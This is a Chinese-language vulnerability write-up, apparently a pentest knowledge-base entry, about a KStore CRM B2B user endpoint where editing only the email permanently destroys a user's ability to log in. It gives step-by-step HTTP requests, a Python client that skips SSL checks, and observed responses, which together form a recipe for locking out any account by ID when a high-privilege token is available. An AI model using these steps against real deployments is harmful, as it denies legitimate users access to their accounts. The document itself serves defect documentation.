# KStore CRM PUT /v1/users/b2b 仅改 email 即静默销毁凭据状态 → 永久登录锁定

> 归类：业务逻辑 / 写入侧副作用（数据完整性 + 定向拒绝服务）。severity=medium。
>
> 一句话：**同一个 PUT 端点既承担「改角色/改归属/改邮箱」的日常运维写入，调用方按正常用法只改 email（userID 不变）就会把该行 `isverified` 由 true 置 false，账号即刻 401，且把 email 回滚后仍 401；DTO 用 `DisallowUnknownFields` 显式拒收任何口令字段，平台 API 侧无恢复手段，只能走邮箱 reset OTP。**
>
> 边界（不超卖）：需要一枚能调用该写面的**高权 Bearer**（低权 `INTEGRATED_DP_OPERATOR` 打同一端点得 500←上游 403 `Action not allowed`），故**不构成权限提升**，只构成数据完整性破坏与「按 userID 定点锁定任意账号」的 DoS 原语。

## 1. 前置条件

| 项 | 说明 |
|---|---|
| 写面 | `PUT https://<crm-host>/v1/users/b2b`（`{stage\|prod}-platform-<brand>-crm.<domain>`） |
| 认证面 | `POST https://<platform-host>/v1/users/b2b/login` —— **登录不在 CRM 主机上**，在真实上游 platform 服务域；在 CRM 主机上打 login 看到的是另一套守卫缺失行为（见 kb「kstore-crm-stage-b2b-login-missing-auth-guard」） |
| 身份 | 一枚 `SUPER_ADMIN` Bearer（JWT payload `dpId:\"*\"`、`cpId:\"*\"`） |
| 请求头 | `Authorization: Bearer <token>`、`storeId: <store-slug>`（**必带**，缺失时该主机 401\|103）、`Source: website`、`Content-Type: application/json` |
| 网络 | 必须直连：`curl --noproxy '*'` 或 python `http.client` / `requests(trust_env=False)`，SSL 不校验。本机 mitmproxy 会改写响应，是本类目标第一假阴性来源 |
| 测试数据 | 一个**自持**测试账号，先记录 `email` / `role` / `associatedDpID` 原值。本条后果**不可逆**，不要对真实用户账号执行 |

## 2. 复现步骤

### 0) 最小直连客户端

`http.client` 不走 `http_proxy` 环境变量，天然直连，适合本类目标：

```python
import http.client, json, ssl

CTX = ssl._create_unverified_context()

def req(host, method, path, body=None, token=None, extra=None):
    c = http.client.HTTPSConnection(host, 443, context=CTX, timeout=25)
    h = {"Accept": "application/json"}
    data = None
    if body is not None:
        h["Content-Type"] = "application/json"
        data = json.dumps(body).encode()
    if token:
        h["Authorization"] = "Bearer " + token
    if extra:
        h.update(extra)
    c.request(method, path, body=data, headers=h)
    r = c.getresponse(); raw = r.read(); c.close()
    return r.status, raw
```

`CRM = "<crm-host>"`、`AUTH = "<platform-host>"`、`H_CRM = {"storeId": STORE, "Source": "website"}`。

### 1) 基线（阳性对照，必做）

```http
GET /v1/users/b2b?limit=200&email=<urlencode(TEST_EMAIL)> HTTP/1.1
Host: <crm-host>
Authorization: Bearer <SUPER_ADMIN_JWT>
storeId: <store-slug>
Source: website
```

实测：`200 | 375B`，`users[]` 恰 1 行，关键字段：

```json
{"userid":"<UID>","email":"<TEST_EMAIL>","role":"INTEGRATED_DP_OPERATOR","associateddpid":"<DP>","isverified":true,"ispasswordreset":true,"twofactorenabled":false}
```

```http
POST /v1/users/b2b/login HTTP/1.1
Host: <platform-host>
Content-Type: application/json

{"email":"<TEST_EMAIL>","password":"<REDACTED>"}
```

实测：**`200 | 894B`**，返回 `{"token":"eyJ..."}`，JWT payload：

```json
{"userID":"<UID>","role":"INTEGRATED_DP_OPERATOR","dpId":"<DP>","email":"<TEST_EMAIL>"}
```

判据：拿得到 token ⇒ 该账号凭据此刻**确实有效**，后续 401 才有对照意义。

### 2) 触发点：userID 不变，只改 email

```http
PUT /v1/users/b2b HTTP/1.1
Host: <crm-host>
Authorization: Bearer <SUPER_ADMIN_JWT>
storeId: <store-slug>
Source: website
Content-Type: application/json

{"userID":"<UID>","email":"zz-<rand>@example.com","role":"INTEGRATED_DP_OPERATOR","associatedDpID":"<DP>"}
```

实测：**`200 | 325B`**

```json
{"userid":"<UID>","email":"zz-<rand>@example.com","role":"INTEGRATED_DP_OPERATOR","associateddpid":"<DP>","isverified":false,"ispasswordreset":true,"twofactorenabled":false,...}
```

判据：`userid` / `role` / `associateddpid` 全都未变，**只有 email 变，且 `isverified` 由 true 翻 false，响应里没有任何 warning、错误码是 200** ⇒ 静默破坏成立。

### 3) 破坏后的三态观测

| 请求 | 实测 | 含义 |
|---|---|---|
| `GET /v1/users/b2b?limit=200&email=<新邮箱>` | `200 \| 378B`，1 行，`isverified:false` | 新值已落库 |
| `GET /v1/users/b2b?limit=200&email=<原邮箱>` | `200 \| 62B`，`{\"users\":null,...}` | 原拼写已查不到行 |
| `POST /v1/users/b2b/login {新邮箱, 原口令}` | **`401 \| 111B`** `{\"error\":\"Authentication required\",\"errCode\":\"UNAUTHORIZED\"}` | 凭据失效 |
| `POST /v1/users/b2b/login {原邮箱, 原口令}`（改名期间） | `404 \| 110B` `RECORD_NOT_FOUND` | 用户名不存在 |

### 4) 回滚：行数据可还原，凭据不可还原（最关键一步）

```http
PUT /v1/users/b2b
{"userID":"<UID>","email":"<TEST_EMAIL>","role":"INTEGRATED_DP_OPERATOR","associatedDpID":"<DP>"}
```

- 写接口：`200 | 322B`
- `GET ?email=<原邮箱>` 回读：`userid` / `email` / `role` / `associateddpid` 与初始**逐字一致**
- **但** `POST /v1/users/b2b/login {<原邮箱>, 原口令}` → **`401 | 111B`**（基线同一请求 `200 | 894B`）

⇒ 「回滚 email」只修好了行数据，**凭据状态已被永久销毁**，不可原地恢复。注意回滚后 `isverified` 仍是 `false`，说明该标记是**粘性**的，不会随 email 写回而复位。

### 5) 为什么 API 侧无法自愈：DTO 拒收一切口令字段

`PUT /v1/users/b2b` 启用 Go 的 `DisallowUnknownFields`，任何口令类字段都被显式拒绝，因此**不能靠 upsert 重种口令**：

| 字段 | 实测 |
|---|---|
| `password` | `400 \| 141B` `{\"error\":\"invalid request body: json: unknown field \\\"password\\\"\"}` |
| `Password` | `400 \| 141B`（unknown field `Password`） |
| `newPassword` | `400 \| 144B` |
| `passwordHash` | `400 \| 145B` |
| `isPasswordReset` | `400 \| 148B` |

5/5 全拒 ⇒ 平台 API 侧不存在恢复入口。

### 6) 唯一恢复路径（带外依赖）

`POST /v1/users/b2b/request-password-reset` → `verify-otp` → 重设口令。需要目标邮箱**真实可收信**，因此对一个 email 已被改走的账号，恢复还要求能收到新邮箱的信 —— 这是运维链上的单点。

### 7) 清理注意

`DELETE /v1/users/b2b` 实测 **405**（该方法不支持）。本轮自建/临时行只能靠其它写面或后台清理；测试前务必确认自己留了回滚手段。

## 3. 判据速查

| 现象 | 判定 |
|---|---|
| PUT 200，但只有回显变化、GET 回读不变 | 只是回显，**不成立** |
| PUT 200 + GET 回读 `isverified` 由 true→false | 静默状态破坏成立 |
| 只改 email、userID 未变，却出现 `isverified:false` | 触发点确认（不是新建行导致的） |
| 改后 login 由 200\|894B 变 401\|111，用同一口令 | 凭据失效成立 |
| 回滚 email（行数据逐字还原）后 login 仍 401\|111 | **不可回滚**成立 |
| 任一口令字段 200 而非 400 unknown field | 「API 无恢复手段」结论推翻 |
| 改前 login 本来就 401 | 基线不成立，先解决取 token/口令/2FA 问题，别归因于本条 |

## 4. 失败常见原因

1. **走了代理**：本机 mitmproxy 会改写响应，200 变 500/000，全部阴性作废。一律 `--noproxy '*'` / `http.client` / `trust_env=False`。
2. **漏了 `storeId` 头**：写面按租户上下文路由，缺头直接 401\|103。
3. **在 CRM 主机上打 login**：那是另一套挂载子树（守卫缺失、回上游存储错误），拿它当认证面会得到完全不同的判据。认证面在真实上游 platform 服务域。
4. **只看 PUT 回显不做 GET 回读**：把「响应原样回显请求体」误判成落库。
5. **没做回滚步骤就下结论「可恢复」**：本条的核心价值正是「行数据可还原但凭据不可还原」，跳过第 4 步会把 severity 判低。
6. **拿 `ispasswordreset` 当判据**：基线该字段就是 `true` 且登录正常，它不反映凭据有效性。
7. **基线账号开了 2FA**：login 会回 `nextStep=TWO_FACTOR_VERIFICATION` 而非 token，需先过 2FA 或换一个自持账号。
8. **对真实用户账号做触发**：不可逆，属于超范围破坏。

## 5. 证伪条件

- 在另一账号上执行「仅改 email」的同一 PUT，login 仍 200 ⇒ 本结论推翻；
- 回滚 email 后 login 自动恢复 200 ⇒「不可回滚」结论推翻（实测 401\|111）；
- PUT 接受任一口令类字段并能重设成功 ⇒「API 无恢复手段」结论推翻（实测 5/5 unknown field）。

## 6. 未定项（不影响结论）

未验证锁定究竟由 `isverified=false` 还是口令哈希被清空导致 —— 两者现象一致（均表现为 `401 | 111`），不影响「凭据状态被销毁且不可原地恢复」这一判定。若后续能从 DB/日志侧取证，可补这一层。

## 7. 与同族条目关系

- 本条与 `kstore-crm-users-b2b-role-field-no-enum-whitelist-dpid-wipe` 打的是**同一个 PUT 端点**，但触发字段与后果不同：那条是 `role` 写面无白名单 + 改角色静默清空 `dpId`（授权丢失，写回原角色可恢复）；本条是 `email` 写入触发 `isverified` 置 false（**凭据永久销毁、写回 email 不可恢复**）。两者合用可拼出「一个日常运维写入面同时能造成授权丢失与定向锁定」的完整画像，但都**不能**当权限提升链用。
- 读面相关：`kstore-crm-prod-products-storeid-header-tenant-credential-fu`（storeId 即租户凭据）、`kstore-crm-b2b-refresh-route-missing-auth-guard`、`kstore-crm-stage-b2b-login-missing-auth-guard` 同属该 CRM 的鉴权面缺陷。

## 8. 附带观察（非本条结论，交后续规划）

`GET /v1/users/b2b?limit=200` 的游标分页失效：连续 21 页 `nextCursor` 恒为同一值、`hasMore` 恒 true、每页返回同一批 200 行，全量用户列表无法翻页（与同族订单列表的同类缺陷同形）。复现本条时**不要**依赖全量列表做覆盖率判断，用 `?email=` 精确过滤。